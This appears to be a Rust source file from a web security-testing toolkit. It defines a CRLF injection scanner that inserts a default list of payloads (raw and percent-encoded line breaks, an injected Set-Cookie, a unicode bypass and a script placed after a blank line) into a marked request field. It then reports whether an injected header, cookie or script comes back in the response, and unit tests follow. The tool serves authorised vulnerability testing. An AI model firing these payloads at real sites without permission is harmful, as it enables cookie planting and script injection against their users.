//! Inject CRLF payloads at the `§`
//! marker and report whether an injected header or script survived into the
//! response (header injection / log forgery / open-redirect chains).

use std::sync::PoisonError;
use std::time::Duration;

use rever_tools_api::tool::{BoxFuture, Tool, ToolContext, ToolDef};
use rever_tools_api::utils::{ToolResult, err, ok};
use rever_tools_http::{RequestSpec, build_request_spec, restore_marker, send};
use serde_json::{Value, json};

use crate::args::{strings, text, validate};
use crate::common::{has_marker, is_json, json_string_text, mark_param};
use crate::{pretty, schema};

/// The default CRLF payload set, verbatim from crlf.ts.
const CRLF_PAYLOADS: &[&str] = &[
    "\r\nX-Injected: 1",
    "%0d%0aX-Injected:%201",
    "%0d%0aSet-Cookie:%20injected=1",
    "\r\n\r\n<script>alert(1)</script>",
    // unicode CR/LF bypass
    "%E5%98%8A%E5%98%8DX-Injected: 1",
    "%0aSet-Cookie:%20pwn=1",
];

const SEND_TIMEOUT: Duration = Duration::from_secs(15);

/// The script the fourth default payload plants after its blank line.
const SCRIPT: &str = "<script>alert(1)</script>";

/// Replace every `§` marker in the url, header values, and body with `payload`. A JSON
/// body takes it escaped: a raw line break there is a body no server reads.
fn substitute(base: &RequestSpec, payload: &str) -> RequestSpec {
    RequestSpec {
        url: base.url.replace('§', payload),
        method: base.method.clone(),
        headers: base
            .headers
            .iter()
            .map(|(name, value)| (name.clone(), value.replace('§', payload)))
            .collect(),
        body: base.body.as_deref().map(|body| {
            if is_json(base) {
                body.replace('§', &json_string_text(payload))
            } else {
                body.replace('§', payload)
            }
        }),
        binary_body: base.binary_body.clone(),
    }
}

/// The `name=value` a `Set-Cookie` payload plants, for checking it came back.
fn planted_cookie(payload: &str) -> Option<&str> {
    let at = payload.to_ascii_lowercase().find("set-cookie:")? + "set-cookie:".len();
    let rest = payload[at..].trim_start_matches("%20").trim_start();
    let planted = rest.split(|c: char| c.is_whitespace() || c == ';').next()?;
    planted.contains('=').then_some(planted)
}

/// Whether the payload got through as a header: `X-Injected`, or the cookie a
/// `Set-Cookie` payload plants, is on the response. `headers` are the response's,
/// with lowercased names.
fn header_injected(headers: &[(String, String)], payload: &str) -> bool {
    if headers.iter().any(|(name, _)| name == "x-injected") {
        return true;
    }
    planted_cookie(payload).is_some_and(|planted| {
        headers.iter().any(|(name, value)| {
            name == "set-cookie" && value.to_ascii_lowercase().contains(planted)
        })
    })
}

/// Whether a payload carries a CR or an LF, raw or percent-encoded.
fn has_crlf(payload: &str) -> bool {
    payload.contains(['\r', '\n'])
        || ["%0d", "%0a", "%0D", "%0A"]
            .iter()
            .any(|encoded| payload.contains(encoded))
}

/// Whether a script in the body is an injection: the payload has a CR/LF that
/// could end the headers, and the same payload without it does not land in the
/// body too. An app that echoes the value shows the script either way, and that
/// is a reflection, not a CRLF injection.
fn script_injected(payload: &str, body_has_script: bool, control_body_has_script: bool) -> bool {
    body_has_script && has_crlf(payload) && !control_body_has_script
}

/// The payload with every CR and LF taken out, raw or percent-encoded.
fn without_crlf(payload: &str) -> String {
    let mut out = payload.replace(['\r', '\n'], "");
    for encoded in ["%0d", "%0a", "%0D", "%0A"] {
        out = out.replace(encoded, "");
    }
    out
}

pub struct CrlfTest;

impl Tool for CrlfTest {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "crlf_test",
            "Inject CRLF payloads into a request URL/body/header (marker `§`) and report whether injected headers appear in the response (header injection / log forgery / open redirect chains).",
            schema(
                json!({
                    "requestId": { "type": "string", "description": "Base requestId with § marker, or with the parameter named by `param`" },
                    "param": {
                        "type": "string",
                        "description": "Mark this query parameter or form field yourself; then the request needs no staged § marker"
                    },
                    "payloads": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "Override default CRLF payloads (max 500)"
                    }
                }),
                &["requestId"],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let request_id = text(&args, "requestId").unwrap_or_default().to_owned();

            // Lock the store only long enough to build the spec; the sends below
            // must not hold it.
            let mut base = {
                let store = ctx.traffic.lock().unwrap_or_else(PoisonError::into_inner);
                match build_request_spec(&store, Some(&request_id), None) {
                    Ok(spec) => restore_marker(spec),
                    Err(error) => return err(error),
                }
            };
            if let Some(param) = text(&args, "param")
                && !mark_param(&mut base.url, &mut base.body, param)
            {
                return err(format!(
                    "param {param} is neither a query parameter nor a form field of the request"
                ));
            }
            if !has_marker(&base) {
                return err(
                    "marker § not found in request: pass param (the query parameter or form field to test) or stage a request with a § marker first",
                );
            }

            let list = strings(&args, "payloads")
                .filter(|list| !list.is_empty())
                .unwrap_or_else(|| CRLF_PAYLOADS.iter().map(|p| (*p).to_owned()).collect());
            // zod's `.max(500)`: don't fan out past the cap.
            let list: Vec<String> = list.into_iter().take(500).collect();

            let mut results = Vec::with_capacity(list.len());
            let mut vulnerable = false;
            for payload in &list {
                let out = send(&substitute(&base, payload), SEND_TIMEOUT).await;
                let injected = header_injected(&out.headers, payload);
                let body_has_script = out.body.contains(SCRIPT);
                // The control that tells a reflection from an injection goes out
                // only once the script showed up.
                let control_has_script = body_has_script
                    && has_crlf(payload)
                    && send(&substitute(&base, &without_crlf(payload)), SEND_TIMEOUT)
                        .await
                        .body
                        .contains(SCRIPT);
                let script = script_injected(payload, body_has_script, control_has_script);
                if injected || script {
                    vulnerable = true;
                }
                let headers: serde_json::Map<String, Value> = out
                    .headers
                    .iter()
                    .map(|(name, value)| (name.clone(), json!(value)))
                    .collect();
                results.push(json!({
                    "payload": payload,
                    "status": out.status,
                    "injectedHeaderPresent": out.header("x-injected").is_some(),
                    "responseHeaders": headers,
                    "bodyHasScript": body_has_script,
                    "injected": injected || script,
                }));
            }

            ok(pretty(
                &json!({ "vulnerable": vulnerable, "results": results }),
            ))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use rever_core::traffic::Headers;

    fn spec(url: &str, headers: &[(&str, &str)], body: Option<&str>) -> RequestSpec {
        RequestSpec {
            url: url.to_owned(),
            method: "GET".to_owned(),
            headers: headers
                .iter()
                .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
                .collect::<Headers>(),
            body: body.map(str::to_owned),
            binary_body: None,
        }
    }

    #[test]
    fn finds_marker_anywhere_in_url_header_or_body() {
        assert!(has_marker(&spec("https://x.test/a?q=§", &[], None)));
        assert!(has_marker(&spec("https://x.test/a", &[("X-H", "§")], None)));
        assert!(has_marker(&spec("https://x.test/a", &[], Some("b=§"))));
        assert!(!has_marker(&spec(
            "https://x.test/a",
            &[("X-H", "v")],
            Some("b=1")
        )));
    }

    #[test]
    fn substitution_replaces_markers_in_all_fields_with_payload() {
        let base = spec("https://x.test/a?q=§", &[("X-H", "pre§post")], Some("b=§"));
        let out = substitute(&base, "\r\nX-Injected: 1");
        assert_eq!(out.url, "https://x.test/a?q=\r\nX-Injected: 1");
        assert_eq!(
            out.headers.get("X-H").map(String::as_str),
            Some("pre\r\nX-Injected: 1post")
        );
        assert_eq!(out.body.as_deref(), Some("b=\r\nX-Injected: 1"));
        // A field without a marker is untouched.
        assert_eq!(out.method, "GET");
    }

    fn headers(list: &[(&str, &str)]) -> Vec<(String, String)> {
        list.iter()
            .map(|(name, value)| ((*name).to_owned(), (*value).to_owned()))
            .collect()
    }

    #[test]
    fn a_planted_cookie_counts_like_the_injected_header() {
        let injected = headers(&[("x-injected", "1")]);
        let cookie = headers(&[("set-cookie", "injected=1; Path=/")]);
        let plain = headers(&[("content-type", "text/plain")]);
        assert!(header_injected(&injected, CRLF_PAYLOADS[0]));
        assert!(header_injected(&cookie, CRLF_PAYLOADS[2]));
        assert!(header_injected(&cookie, "Set-Cookie: injected=1; Path=/"));
        // The cookie the payload names and no other.
        assert!(!header_injected(&cookie, CRLF_PAYLOADS[5]));
        assert!(!header_injected(&plain, CRLF_PAYLOADS[0]));
    }

    #[test]
    fn a_script_the_body_echoes_anyway_is_not_an_injection() {
        // The payload has a CRLF and the script is in the body: an injection,
        // unless the same payload without its CR/LF lands there too.
        assert!(script_injected(CRLF_PAYLOADS[3], true, false));
        assert!(!script_injected(CRLF_PAYLOADS[3], true, true));
        assert!(!script_injected(CRLF_PAYLOADS[3], false, false));
        // Without a CR/LF the payload cannot end the headers.
        assert!(!script_injected(SCRIPT, true, false));
    }

    #[test]
    fn the_control_payload_is_the_one_sent_without_its_line_breaks() {
        assert_eq!(without_crlf(CRLF_PAYLOADS[3]), SCRIPT);
        assert_eq!(without_crlf("%0d%0aX-Injected:%201"), "X-Injected:%201");
        assert!(has_crlf(CRLF_PAYLOADS[1]));
        assert!(!has_crlf(SCRIPT));
    }

    #[test]
    fn default_payload_set_matches_crlf_ts() {
        assert_eq!(CRLF_PAYLOADS.len(), 6);
        assert_eq!(CRLF_PAYLOADS[0], "\r\nX-Injected: 1");
        assert_eq!(CRLF_PAYLOADS[3], "\r\n\r\n<script>alert(1)</script>");
    }
}
